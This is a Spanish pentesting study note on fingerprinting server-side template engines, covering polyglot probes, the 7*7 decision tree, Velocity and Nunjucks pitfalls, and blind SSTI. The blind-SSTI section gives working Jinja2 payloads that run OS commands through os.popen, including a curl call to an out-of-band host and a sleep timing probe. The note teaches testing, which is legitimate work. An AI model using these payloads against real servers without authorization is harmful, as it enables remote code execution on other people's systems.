---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Server-Side/SSTI
Descripción: "El polyglot de confirmación carácter a carácter y el árbol de 7*7 con sus dos agujeros - Velocity, que no evalúa, y Nunjucks, que se hace pasar por Jinja2"
Fecha de actualización: 2026-12-27
Nota previa: "[[00 - Motores de plantillas e introducción a SSTI]]"
Nota siguiente: "[[02 - Explotación de SSTI - Jinja2]]"
Area: "[[SSTI.base|SSTI]]"
---

Identificar el motor **no es un paso previo opcional, es el paso que decide el ataque**: en [[02 - Explotación de SSTI - Jinja2|Jinja2]] se navegan atributos de objetos Python, en [[03 - Explotación de SSTI - Twig|Twig]] se abusan *callables* de cuatro filtros, y en Handlebars no hay payload de plantilla en absoluto. <mark style="background: #FF5582A6;">Equivocarse de motor no da "el payload no funciona", da media tarde perdida persiguiendo un filtro que no existe</mark>.

# Paso 1 · Confirmar que hay un motor evaluando

El método es el de cualquier inyección: meter caracteres con significado sintáctico y ver si rompen el parser. El *string* canónico, [el de PortSwigger](https://portswigger.net/web-security/server-side-template-injection), reúne los delimitadores de todas las familias:

```text
${{<%[%'"}}%\
```

No es una cadena mágica, es la unión de los delimitadores de apertura y cierre de cada familia de motores:

| Fragmento | A quién apunta |
| - | - |
| `${` | Freemarker, Mako, Thymeleaf, JSP EL |
| `{{` | Jinja2, Twig, Nunjucks, Handlebars, Liquid |
| `<%` | ERB (Ruby), EJS (Node), Razor/ASP clásico |
| `[%` · `%]` | Template Toolkit (Perl) |
| `'` `"` | cierra el literal de cadena si tu input cae **dentro** de uno |
| `}}` `%` `\` | cierres desparejados, para romper el parser desde el otro lado |

<mark style="background: #ADCCFFA6;">Si la app es vulnerable, esta cadena viola la sintaxis de la plantilla y provoca un error</mark>, normalmente un `500`. Pero <mark style="background: #FFB8EBA6;">un error **no confirma SSTI**</mark>: confirma que algo se atraganta con tu entrada, que es lo mismo que te diría una SQLi o un parser XML. La confirmación real llega en el paso 2, cuando veas **evaluación**.

> [!tip]+ Lee el error, no solo el código de estado
> El *stack trace* de un error de plantilla suele regalarte el motor y la versión de una sentada: `jinja2.exceptions.TemplateSyntaxError`, `Twig\Error\SyntaxError`, `freemarker.core.ParseException`, `Nunjucks Template render error`. <mark style="background: #FFB86CA6;">Eso te ahorra todo el árbol de decisión de abajo</mark>. Si la app devuelve un `500` genérico, mira igualmente la cabecera `X-Powered-By`, el `package.json`, el bundle del front ([[29 - Recon de JavaScript]]) y los comentarios HTML.

# Paso 2 · El árbol de `7*7`

La técnica clásica explota que cada motor evalúa la aritmética con un delimitador distinto:

```mermaid
flowchart TD
    S["Inyectar {{7*7}} y ${7*7}"] --> Q1{"¿{{7*7}} = 49?"}
    Q1 -->|Sí| Q2{"¿{{7*'7'}} = ?"}
    Q2 -->|7777777| JINJA["Jinja2 o Nunjucks (Python / Node)"]
    Q2 -->|49| TWIG["Twig (PHP)"]
    Q1 -->|No| Q3{"¿\${7*7} = 49?"}
    Q3 -->|Sí| FM["Freemarker o Mako (Java / Python)"]
    Q3 -->|No| Q4{"¿{7*7} = 49?"}
    Q4 -->|Sí| SMARTY["Smarty (PHP)"]
    Q4 -->|No| Q5{"¿#{7*7} o *{7*7} = 49?"}
    Q5 -->|"#{7*7}"| SLIM["Slim / Pug (Ruby / Node)"]
    Q5 -->|"*{7*7}"| THYME["Thymeleaf (Java)"]
    Q5 -->|No| NO["{{ }} procesado pero sin aritmética → Handlebars"]
```

La prueba que separa los dos motores más comunes es `{{7*'7'}}`:

| Payload y resultado | Motor | Lenguaje | Por qué |
| - | - | - | - |
| `{{7*7}}`→`49` · `{{7*'7'}}`→`7777777` | **Jinja2** (o Nunjucks) | Python / Node | Semántica Python: `int * str` repite la cadena |
| `{{7*7}}`→`49` · `{{7*'7'}}`→`49` | **Twig** | PHP | PHP convierte `'7'` a número y multiplica |
| `${7*7}`→`49` | **Freemarker** o **Mako** | Java / Python | `${ }` envuelve una expresión completa |
| `{7*7}`→`49` | **Smarty** | PHP | Llaves simples |
| `#{7*7}`→`49` | **Slim** o **Pug** | Ruby / Node | Interpolación con `#{ }` |
| `*{7*7}`→`49` | **Thymeleaf** | Java | Sintaxis de selección `*{ }` |
| `{{ }}` desaparece pero `{{7*7}}`≠`49` | **Handlebars** | Node | No tiene sintaxis de operadores |

## Los dos agujeros del árbol

> [!warning]+ Velocity **no** responde a `${7*7}`, aunque medio internet lo liste
> El *user guide* de Apache Velocity 2.3 documenta `${ }` como **notación formal de *referencia***, no de expresión: los ejemplos son `${mudSlinger}`, `${customer.Address}`, `${purchase.getTotal()}` — una variable, una propiedad o una llamada a método. <mark style="background: #8000E1A6;">La aritmética en VTL vive **solo** dentro de `#set`</mark>: *"The RHS can also be a simple arithmetic expression: `#set( $value = $foo * $bar )`"*. Por eso `${7*7}` en Velocity se renderiza **literal**, y meterlo en el mismo grupo que Freemarker y Mako es un error que se propaga desde las *cheat sheets*. La sonda correcta es:
>
> ```text
> #set($x=7*7)$x
> ```
>
> Verificado contra la documentación oficial de Velocity 2.3 el 2026-12-27.

> [!warning]+ Nunjucks se hace pasar por Jinja2 y es otro bicho
> Nunjucks es un puerto de Jinja2 a JavaScript: <mark style="background: #FF5582A6;">mismos delimitadores y misma semántica de `7*'7'`</mark>. El árbol no los separa. Y la explotación no se parece en nada —en Jinja2 recorres `__globals__`, en Nunjucks la vía es una función concreta— así que confundirlos cuesta caro. Lo que los separa es el *stack*: cabecera `X-Powered-By: Express`, cookie `connect.sid`, errores con `at Object.<anonymous>`. Los motores de Node, en [[05 - SSTI en motores de JavaScript y .NET|la nota 05]].

> [!important]+ El trío `${7*7}` sigue sin desambiguar
> Quitada Velocity, quedan **Freemarker** y **Mako** compartiendo `${7*7}`→`49`, con payloads de RCE que no se parecen (ver [[04 - Evasión de filtros y sandbox en SSTI|la nota 04]]). Los separa un segundo test: `${7*'7'}` da **error** en Freemarker (no multiplica cadena × entero), y **Mako** se delata por su sintaxis Python embebida —bloques `<% ... %>` y `<%! ... %>` junto a `${ }`—.

# Paso 3 · Cuando el árbol no basta: el enfoque por polyglots

El árbol de `7*7` tiene un límite estructural: asume que el motor **evalúa aritmética** y que **refleja la salida**. Falla con Handlebars, con EJS y con cualquier motor cuyo resultado no vuelva.

La alternativa rigurosa es la [**template-injection-table** de Hackmanit](https://github.com/Hackmanit/template-injection-table): en vez de una sonda aritmética, usa un juego de *polyglots* —unos diseñados para provocar error, otros para pasar sin error pero modificando la salida— y publica, **por motor y por versión concreta**, qué devuelve cada uno (`Error`, `Unmodified`, `Empty`, o la cadena exacta). Cubre 44 motores en 8 lenguajes, y sus datos son mediciones, no deducciones.

<mark style="background: #FFB8EBA6;">El uso práctico es al revés de como parece</mark>: no lanzas los 14 polyglots: lanzas dos o tres, apuntas la respuesta exacta, y la buscas en la tabla para ver qué motores la producen. Es búsqueda inversa por huella, no fuerza bruta.

# SSTI a ciegas

Si sospechas SSTI pero `{{7*7}}` no vuelve evaluado —porque el input alimenta una plantilla de **email**, de **PDF** o de **log**—, el oráculo tiene que ser otro:

- **Interacción OOB**, que es la fiable: que el payload fuerce una petición a tu `interactsh` o Collaborator. En Jinja2, `{{ lipsum.__globals__.os.popen('curl http://ID.oast.pro').read() }}`.
- **Retardo medible**: `{{ lipsum.__globals__.os.popen('sleep 10').read() }}`, con <mark style="background: #8000E1A6;">el mismo protocolo estadístico que una [[06 - Identificar SQLi basada en tiempo|SQLi temporal]]</mark> —varias muestras y una mediana, no una medición suelta—.
- **El canal de salida como oráculo**: si el render acaba en un PDF o un email que tú recibes, ese documento *es* la respuesta, aunque el HTTP devuelva `200` vacío. Es exactamente el caso del [[02 - Explotación de SSTI - Jinja2|reporte de Uber]].

> [!important]+ El contexto manda sobre el payload
> Tu input cae en algún sitio concreto: dentro de un literal de cadena, dentro de un atributo HTML, dentro de un comentario de plantilla. <mark style="background: #FF5582A6;">Si `{{7*7}}` no se evalúa, el motor puede estar ahí y tu payload estar mal colocado</mark>. Prueba a **cerrar** el contexto previo (`'}}`, `"%}`) antes de concluir que no hay SSTI. Los escáneres como [[08 - Arsenal de herramientas SSTI|SSTImap]] automatizan ese barrido de contextos y firmas, y es para lo que de verdad valen.

> [!info]+ Fuentes
> - [PortSwigger — Identifying SSTI](https://portswigger.net/web-security/server-side-template-injection#identify) — polyglot verificado verbatim el 2026-12-27
> - [Apache Velocity 2.3 — User Guide](https://velocity.apache.org/engine/2.3/user-guide.html) — *Formal Reference Notation* y *Math*: la base de la errata de `${7*7}`
> - [`Hackmanit/template-injection-table`](https://github.com/Hackmanit/template-injection-table) — 44 motores medidos por versión
> - [PayloadsAllTheThings — SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)

Identificado el motor, la explotación diverge. Empezamos por el más común en stacks Python: [[02 - Explotación de SSTI - Jinja2]].
